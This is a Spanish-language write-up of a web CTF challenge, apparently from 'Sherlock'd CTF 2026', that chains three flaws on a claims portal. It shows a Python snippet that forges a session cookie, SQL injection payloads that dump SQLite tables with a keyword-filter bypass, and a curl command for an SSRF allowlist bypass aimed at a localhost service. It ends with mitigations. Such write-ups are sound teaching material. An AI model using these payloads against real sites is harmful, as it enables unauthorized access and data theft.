---
description: "Web: de visitante a la bóveda encadenando tres fallas."
icon: building-columns
cover: ../../.gitbook/assets/cover-ctf.jpg
coverY: 0
layout:
  cover:
    visible: true
    size: full
---


# Cinderhall Claims Bureau

`web` `cookies` `sqli` `sqlite` `ssrf`

| Campo | Valor |
| --- | --- |
| Evento | Sherlock'd CTF 2026 |
| Categoría | Web |
| Objetivo | Un portal de reclamos con una "bóveda nocturna" |

## Resumen

Encadené tres fallas. Una cookie de sesión que no verificaba la firma me subió el nivel de acceso. Una SQLi en el buscador expuso la configuración de un servicio interno de "auditoría nocturna". Un SSRF con bypass de allowlist me dejó llamar a ese servicio y abrir la bóveda.

{% hint style="info" %}
El enunciado avisaba que el portal "no tiene paciencia para el ruido". Había rate limiting, así que trabajé todo a mano con `curl` y sin fuerza bruta.
{% endhint %}

## 1. Reconocimiento

La landing tenía un tablero público de expedientes y formularios de registro y login. Me registré como visitante y revisé la cookie de sesión: era `base64url(payload).base64url(firma)` con un campo `clearance` en 1. La bóveda respondía `401 INSPECTOR CLEARANCE REQUIRED`.

## 2. Falla 1: la firma de la cookie no se verifica

Cambié `clearance` a 3 y reutilicé la firma original:

{% code title="forjar_cookie.py" %}
```python
import base64, json
p, s = cookie.split('.')
d = json.loads(base64.urlsafe_b64decode(p + '=='))
d['clearance'] = 3
p2 = base64.urlsafe_b64encode(
    json.dumps(d, separators=(',', ':'), sort_keys=True).encode()
).decode().rstrip('=')
forged = p2 + '.' + s
```
{% endcode %}

La bóveda pasó de `401` a `403 VAULT LOCKED, night audit incomplete`, y aparecieron rutas nuevas: un buscador de expedientes, un "mirror desk" y la bóveda.

## 3. Falla 2: SQL injection en el buscador

```bash
q=%' AND 1=1 AND '%'='     # devuelve filas
q=%' AND 1=2 AND '%'='     # 0 filas
q=%' ORDER BY 3-- -        # ok, ORDER BY 4 da error: 3 columnas
```

Había un filtro para `UNION SELECT`, que se evade con `UNION ALL SELECT` o con comentarios `/**/`.

```sql
zz' UNION ALL SELECT name,sql,type FROM sqlite_master-- -
zz' UNION ALL SELECT name,value,'' FROM config-- -
```

La tabla `config` tenía la clave, la ruta y el puerto de un servicio interno de auditoría nocturna en `127.0.0.1`. La tabla `users` tenía un campo `reconciled`: la bóveda exigía que el usuario estuviera "reconciliado" por esa auditoría.

## 4. Falla 3: SSRF con bypass de allowlist

El "mirror desk" hacía una petición del lado del servidor, pero solo aceptaba URLs que empezaran con un dominio aprobado. Revisaba el texto de la URL, no el host real, así que lo evadí con la parte de usuario de la URL:

```bash
curl -s -b "warrant=$F" -X POST https://<objetivo>/mirror \
  --data-urlencode 'url=http://<dominio-aprobado>@127.0.0.1:<puerto>/<ruta-auditoria>?key=<clave>&uid=<mi-uid>'
# NIGHT AUDIT ACCEPTED
```

Probé varios nombres de parámetro hasta dar con la combinación de clave y uid.

## 5. La bóveda y el mostrador

Con el usuario reconciliado, la bóveda entregaba la primera parte de la flag y una clave para un "mostrador". El mostrador validaba contra las credenciales del equipo en la plataforma del CTF y agregaba una marca única por equipo a la flag, un buen diseño contra el reparto de flags.

{% hint style="danger" %}
No publico la flag, la clave del servicio interno ni la clave del mostrador.
{% endhint %}

## 6. Lecciones aprendidas

* Un payload de cookie firmado no sirve de nada si el servidor no recalcula la firma.
* Los filtros por palabra clave contra SQLi se evaden fácil.
* Un SSRF convierte "solo accesible desde localhost" en accesible desde afuera.

## 7. Mitigación

* Verificar siempre la firma de la cookie con HMAC y comparación en tiempo constante, o usar sesiones del lado del servidor.
* Usar consultas parametrizadas.
* No guardar secretos en tablas que la aplicación puede leer, y separar privilegios.
* En un SSRF, validar el host ya parseado, bloquear la parte de usuario de la URL, las IP privadas y las redirecciones.
